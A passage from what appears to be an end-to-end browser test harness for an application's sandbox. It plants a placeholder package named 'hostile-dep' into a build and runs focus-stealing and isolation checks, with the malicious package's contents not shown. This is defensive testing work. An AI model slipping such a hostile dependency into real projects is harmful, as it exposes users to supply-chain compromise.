  step("a card is answered by Enter while the application takes the focus fifty times a second, giving it back at once or keeping it: it is taken down as it takes it, the card says so, and it is loaded anew after");
}

await proof(async (keep) => {
  home = keep(await stubHome({ dist: at("../dist") }));
  // Chrome's own popup blocker would hide a frame that was let open one: the sandbox is what is tried here.
  page = keep(await engine({ flags: ["--disable-popup-blocking"] }));
  ({ sign } = person(page, KERNEL));
  const said = (why) => {
    console.error(`\nFAILED in ${ENGINE} after ${passed} steps`);
    console.error(home.probes);
    throw why;
  };
  await isolated().catch(said);
  const copy = keep(await planting({ "hostile-dep": HOSTILE_PACKAGE }, page.folder));
  await copy.build("app/src/main.ts", 'import "hostile-dep";', true);
  home = keep(await stubHome({ dist: copy.dist }));
  await hostile().catch(said);
  console.log(`\n${passed} steps passed in ${ENGINE}`);
}, 120_000);
